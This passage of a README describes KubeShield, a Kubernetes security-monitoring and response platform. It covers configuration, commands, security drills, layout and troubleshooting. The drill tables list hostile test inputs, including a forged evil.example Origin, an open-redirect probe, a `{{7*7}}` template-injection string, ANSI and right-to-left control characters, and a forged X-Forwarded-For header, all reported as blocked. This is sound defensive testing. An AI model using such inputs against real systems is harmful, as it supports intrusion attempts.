| `INCIDENT_LINK_BACK_SECONDS`, `INCIDENT_MAX_DETECTIONS` | `3600`, `5000` | correlator, rebuild |
| `SCORING_FILE` | `rules/scoring.yaml` | correlator, rebuild |
| `API_HOST`, `API_PORT` | `127.0.0.1`, `4100` | read API (a non-loopback host is logged as a warning) |
| `API_READ_KEY` | generated by `npm run env:init` (64+ hex characters) | read API |
| `API_MAX_LIMIT` | `200` | read API |
| `WEB_HOST`, `WEB_PORT` | `127.0.0.1`, `3000` | web app (exits with a clear message if the port is taken) |
| `WEB_ORIGIN` | `http://127.0.0.1:3000` | web app (Origin check; `Secure` cookies only when it is `https://`) |
| `WEB_DATABASE_URL` | `postgres://ks_web:<generated>@127.0.0.1:5433/kubeshield` | web app, `users:*` |
| `WEB_API_URL` | `http://127.0.0.1:4100` | web app's server (where it finds the read API) |
| `SESSION_TTL_HOURS`, `SESSION_IDLE_MINUTES` | `12`, `120` | web app (absolute and idle session expiry) |
| `LOGIN_MAX_FAILURES`, `LOGIN_WINDOW_MINUTES` | `5`, `15` | web app (per-email lockout; the window is also its length) |
| `LOGIN_IP_MAX_FAILURES` | `20` | web app (failures from one client address per window) |
| `LOGIN_GLOBAL_WARN_FAILURES` | `200` | web app (failures across all emails that log a warning; blocks nobody) |
| `WEB_TRUSTED_PROXIES` | empty | web app (proxy addresses whose `X-Forwarded-For` is believed) |
| `INCIDENTS_POLL_SECONDS` | `10` | web app (incidents and responses lists; paused while the tab is hidden) |
| `RESPONSES_POLL_SECONDS` | `3` | web app (an open request page, while the request is moving) |
| `RESPONSE_REQUEST_TTL_MINUTES` | `30` | responder, web app (unapproved requests expire) |
| `RESPONSE_APPROVED_MAX_AGE_MINUTES` | `5` | responder (an approval not started expires) |
| `RESPONDER_DATABASE_URL` | `postgres://ks_responder:<generated>@127.0.0.1:5433/kubeshield` | responder |
| `RESPONDER_KUBECONFIG` | `.kube/kubeshield-responder.kubeconfig` | responder (its only cluster credential) |
| `RESPONSE_EXECUTE` | `false` | responder (safety switch; only `true` applies anything) |
| `RESPONSE_NAMESPACES` | `payments,batch,platform,legacy` | responder (must match the RoleBindings) |
| `RESPONDER_POLL_MS`, `RESPONDER_STALE_EXECUTING_SECONDS` | `2000`, `60` | responder |
| `LOG_LEVEL` | `info` | all |

Postgres is on host port **5433** (not 5432) so it never clashes with a Postgres installed
on your machine. Redis, Postgres, ingest, the read API and the kind API server listen on
`127.0.0.1` only. `npm run db:migrate` also creates the `ks_correlator`, `ks_api` and `ks_web`
and `ks_responder` roles and sets their passwords from the URLs above. `ks_web` can touch only
the sign-in tables and the response tables (it creates requests and records decisions; it
cannot write the audit). It cannot read events, detections or incidents (the web app reads
those through the API). `ks_responder` reads and updates requests, adds only Kubernetes-call
rows to the audit, and sees nothing of users but id, role and status.

## Commands

| Command | What it does |
| --- | --- |
| `npm run dev` | Ingest, worker, k8s watcher, correlator, read API, web app and (after `k8s:responder-creds`) the responder |
| `npm run web` | The web app alone, in development mode (http://127.0.0.1:3000) |
| `npm run web:build`, `npm run web:start` | Production build of the web app, and serving it |
| `npm run users:create`, `users:list`, `users:disable` | Manage dashboard users (see "Users and roles") |
| `npm run db:migrate` | Applies new files from `db/migrations/` (safe to run repeatedly) |
| `npm run db:count` | Shows how many events are stored, by rule and priority |
| `npm run sim -- ...` | The simulator |
| `npm run inspect -- ...` | Look at events, detections, workloads, incidents and trees; explain; replay |
| `npm run api` | The read API alone |
| `npm run correlate:rebuild` | Compare stored incidents with a fresh computation (`-- --apply` to replace them) |
| `npm run fixtures:gen` | Regenerates the scenario fixtures in `packages/correlation/fixtures` (a test fails if they are stale) |
| `npm run k8s:up`, `k8s:down`, `k8s:watcher-kubeconfig` | The local cluster (above) |
| `npm run k8s:responder-creds`, `k8s:check-netpol` | The responder's identity and token; the NetworkPolicy traffic check |
| `npm run test:cluster` | Tests against the kind cluster (RBAC, dry run, isolate and undo with traffic) |
| `npm run e2e:phase5` | Everything, with a real responder: Phases 1 to 4 again, browser tests, traffic proof, 16 drills (about 25 minutes) |
| `npm run test:unit` | Fast tests, no Docker needed |
| `npm test` | All tests; needs `docker compose up -d`. Uses a separate `kubeshield_test` database |
| `npm run e2e` | The Phase 1 pipeline end to end, against its own database, port and stream prefix |
| `npm run e2e:phase2` | Phase 2 end to end against the kind cluster (creates it if missing) |
| `npm run e2e:phase3` | Phase 3 end to end: every scenario, the rebuild check and the API, with a 20 s quiet period |
| `npm run e2e:phase4` | The whole stack plus the web app in Chromium: every page in both themes, the graph by keyboard, polling, and the security drills (about 6 minutes) |
| `npm run build` | Type-checks every package (`tsc -b`, strict mode) |
| `npm run env:init` | Creates `.env` with generated secrets; on an existing `.env` it only adds missing keys |

## Breaking it on purpose

Every phase was tested by breaking things while the stack ran. Phase 1: a stopped or
killed worker, a Postgres or Redis outage, poison messages and a 500 per second load lost
nothing and duplicated nothing. Phase 2:

| Drill | Result |
| --- | --- |
| Kubernetes API down 30 s | Watcher logged reconnect attempts 1 to 7 (backoff to 30 s), never crashed, resumed updating workloads |
| Broken rules file | Error naming the rule and field within 3 s; old rules kept detecting; the fix applied within 2 s |
| Event before the workload is known | Events stored `missing`, enriched and rescored by backfill about 25 s after the watcher started |
| Watcher restarted three times | No new violation events; `emitted_violations` unchanged |
| Expired and 120-day suppressions | The first ignored with a warning naming it; the second rejected the file |
| Least privilege | The watcher identity cannot delete or create pods, read secrets or exec; `get secrets` is Forbidden |
| Pod deleted, then events with its old container ID | Still enriched from the retained row |

Phase 3:

| Drill | Result |
| --- | --- |
| Correlator killed (`kill -9`) halfway through 10,000 detections, then restarted | Every detection ended with exactly one outcome; no duplicate or half-written incident; same incidents as a clean run |
| A second correlator started | Exited at once with the lock message; the first kept working |
| Rebuild after the scenarios | `correlate:rebuild` dry run: zero differences |
| Broken `scoring.yaml` while running | Error logged, old scoring kept; the fix was picked up in under 5 s |
| A detection committed late, with the lowest id | Picked up and linked after detections created later had already been processed |
| A late event for a closed incident | Reopened: status open, `reopen_count` 1, explanation updated |
| One pod's processing forced to fail | After 5 attempts its detections were recorded `skipped_error` and logged; other pods carried on |
| Postgres stopped while calling the API | Generic 500s with a request id, no stack trace; recovered when Postgres returned |
| A command line with ANSI codes, newlines, a right-to-left override and `{{7*7}}` | Stored explanation and API response contain only plain, bounded, literal text |
| Writes as `ks_correlator` and `ks_api` | All refused |

Performance: 10,000 detections across 49 pods, loaded with no outcomes, were all decided
about 9 s after the correlator started.

Phase 4 (all run by `npm run e2e:phase4` against a production build, in a real Chromium):

| Drill | Result |
| --- | --- |
| Six wrong passwords for one email | The sixth was refused as "too many attempts" without checking the password; the right password worked again after the window |
| A viewer opens the users page and calls `/api/admin/users` | The calm 404 page and a plain 404 from the API; nothing about users in either |
| A session cookie copied, then sign out, then the cookie reused | Redirected to sign-in |
| An admin disables a viewer who is signed in | The viewer's next request was refused |
| Sign-in and an admin change with `Origin: https://evil.example` | 403 for both (the unit tests also check that nothing is recorded) |
| Sign in with `?next=//evil.example` | Landed on `/app/incidents` |
| Read API stopped while the incidents page is open | "Could not load this right now", the live dot went offline, polling kept retrying and the page recovered when the API came back |
| A wrong (well-formed) `API_READ_KEY` in the web app | A loud `CONFIGURATION ERROR` line in the server log, the calm message in the page, a generic 503 from `/api/incidents`, and neither key in any response or log |
| The hostile-command-line incident (markup, ESC[2J, U+202E, U+200B) | Shown as literal text on the list, story, graph and text tree; no script ran and no CSP violation was reported |
| Production client bundle searched for the API key and the API's address | Not found |

Phase 5 (all run by `npm run e2e:phase5` against a real responder on the kind cluster):

| # | Drill | Result |
| --- | --- | --- |
| 1 | An analyst approves someone else's request | 404, status unchanged |
| 2 | An admin approves their own request (page, API, raw SQL as `ks_web`) | No button; 403; the database refuses |
| 3 | A viewer opens an incident and posts a request anyway | No Respond button; 404 |
| 4 | A request with an added `pod` or `namespace` key | 400, nothing inserted |
| 5 | The pod changes between approval and execution | Recreated under the same name: failed `pod_replaced`. A Deployment's replacement has a new name: failed `pod_not_found`. No policy, no label |
| 6 | An approved isolation with execution off | Simulated; no new NetworkPolicy, labels unchanged |
| 7 | The responder started with an admin kubeconfig; a pod delete with its own | Exits 1 printing the table; Forbidden |
| 8 | Another policy allows traffic to the pod | Invalid `partial_isolation`, naming the policy |
| 9 | Isolation asked for a `kube-system` pod | Invalid `namespace_not_allowed`, no cluster call |
| 10 | The responder killed right after creating the policy, then restarted | Done; exactly one policy; label added once |
| 11 | Probe, isolate, probe, undo, probe | Reaches; times out; reaches; cluster identical to before |
| 12 | UPDATE and DELETE on the audit as both app roles | Permission denied every time |
| 13 | 21 failed sign-ins from one address; a second address; a forged `X-Forwarded-For` | 21st refused; second address works; forged header ignored; global warning logged |
| 14 | Approving a request past its time limit | Expired; 409 |
| 15 | Two admins approving at the same moment | One 200, one 409, one approval in the trail |
| 16 | A request sent while the responder is stopped | Waits in planning with the offline banner; continues after restart |

## Repository layout

```
packages/shared/      schemas, normalize(), config parser, stream names, workload and detection types
packages/detection/   the rule engine: plain objects in, detections out (no Redis, Postgres or Kubernetes)
packages/correlation/ Phase 3 pure logic: sessions, process trees, scoring, explanations, sanitiser; fixtures
services/ingest/      the HTTP API (app.ts builds it, server.ts listens)
services/worker/      consumer loop, reclaim, enrichment, detection, rule hot reload, backfill
services/k8s-watcher/ informers, owner resolution, workload store, configuration checks, emitter
services/correlator/  queue, advisory lock, per-pod transactions, scoring hot reload
services/api/         the read API (GET only)
services/responder/   carries out approved responses: self-check, poll loop, plan, isolate, undo (the only
                      writer to the cluster); cluster-tests/ need kind
apps/web/             the dashboard (Next.js): app/ pages and route handlers, components/, lib/ (API client, auth,
                      layout and scoring helpers), styles/tokens.css, proxy.ts, server.ts, tests/unit and tests/e2e
tools/simulator/      the scenarios (Phase 3: kill-chain, benign-noise, two-pods, pid-reuse, late-bridge) and the CLI
tools/inspect/        events, detections, workloads, explain, replay, incidents, incident, tree
tools/correlate-rebuild/ recompute every incident from detections (dry run by default)
tools/users/          users:create, users:list, users:disable
tools/migrate/        the tiny SQL migration runner and db:count
db/migrations/        numbered .sql files (001 events ... 005 emitted_violations; 006 incidents, 007 outcomes, 008 roles, 009 tree detections; 010 web auth; 011 responses, 012 late calls)
rules/                detections.yaml, suppressions.yaml and scoring.yaml
k8s/                  kind cluster, namespaces, demo workloads, the watcher's RBAC, responder/ (its identity)
scripts/              dev.mjs, e2e.sh, e2e-phase2.sh, e2e-phase3.sh, e2e-phase4.sh, loadgen.ts, init-env.sh, k8s-up.sh, k8s-down.sh, watcher-kubeconfig.sh
```

Services and tools import from the packages; the rebuild tool and tests also reuse the
correlator's store. Only the k8s watcher (read-only) and the responder import the Kubernetes
client; a test checks that no other file does.

## Troubleshooting

| Symptom | Fix |
| --- | --- |
| `permission denied` talking to Docker | Log out and back in after being added to the `docker` group |
| `node`, `kind` or `kubectl: command not found` in a new terminal | Open a new terminal after logging in again; check `~/.bashrc` loads nvm and `~/.profile` adds `~/.local/bin` |
| `port is already allocated` | Something uses 6379 or 5433. Find it with `sudo ss -ltnp`, or change the host port in `docker-compose.yml` and `.env` |
| `Invalid configuration ...` on startup | The message names the variable; fix it in `.env` (`npm run env:init` adds missing keys) |
| Postgres rejects the password after you regenerated `.env` | The database volume keeps the first password. `docker compose down -v` (deletes the data) and start again |
| kind fails or pods crash with "too many open files" | Raise the inotify limits (see the kind "known issues" page): `sudo sysctl fs.inotify.max_user_watches=524288 fs.inotify.max_user_instances=512` |
| Pod stuck in `ImagePullBackOff` | `docker pull` the image, then `kind load docker-image <image> --name kubeshield` |
| Watcher logs that the API refused its token | The 8-hour token expired: `npm run k8s:watcher-kubeconfig` |
| An event stays `missing` | Its container ID is unknown to the watcher. Compare `npm run inspect -- workloads` with the event's `container_id` (the first 12 characters after `containerd://`) |
| `owner_kind` is `Node` for some pods | Expected: control-plane static pods are owned by their node |
| Cluster looks broken after a reboot | `npm run k8s:down && npm run k8s:up` |
| Correlator exits: "another correlator ... is already running" | One per database. Stop the other one (`npm run dev` already starts it) |
| Correlator or API: password authentication failed for `ks_correlator` / `ks_api` | Run `npm run db:migrate`: it sets the role passwords from `.env` |
| API answers 401 | Send the key in the `x-api-key` header (never in the URL); it is `API_READ_KEY` in `.env` |
| `correlate:rebuild -- --apply` refuses | A correlator is running against that database; stop it first |
| Dry run shows `processes` or `status` differences | Trees from before migration 009, or no correlator has swept recently. `--apply` refreshes them |
| An incident never appears for an attack | Each detection's outcome says why: `npm run inspect -- incidents --errors`, or check for `skipped_low` (no detection scored 25+) |
| Sign-in always says "Email or password is wrong" although they are right | Open the app at `http://127.0.0.1:3000` exactly (the cookie and the Origin check do not match `localhost`), and check the account with `npm run users:list` |
| The dashboard says "Could not load this right now" | The read API is not running, or the web app has the wrong `API_READ_KEY` (its log then says CONFIGURATION ERROR) |
| `web app: port 3000 is already in use` | Another process holds it; stop it, or set `WEB_PORT` and `WEB_ORIGIN` together |
| Requests stay in *planning* | The responder is not running (the page says so) or its token expired: `npm run k8s:responder-creds` |
| Responder exits printing a permission table | Its kubeconfig has the wrong rights. Run `npm run k8s:responder-creds`; never point it at your admin kubeconfig |
| An approved isolation ends *simulated* | `RESPONSE_EXECUTE` is not `true` |
| Everything is slow or failing | Run `docker compose ps` first. Half of all errors are "the database is not running" |

## Not in Phase 5

Terminating pods, with evidence saved first (Phase 6, with real Falco). Isolation that lifts
itself, notifications to Slack, email or webhooks, responses without a human, tamper-evident
audit and running the platform inside the cluster. The dashboard pages marked "soon"
(detections, workloads, rules) are not built. Incidents are per pod, and the read API has no
rate limit.
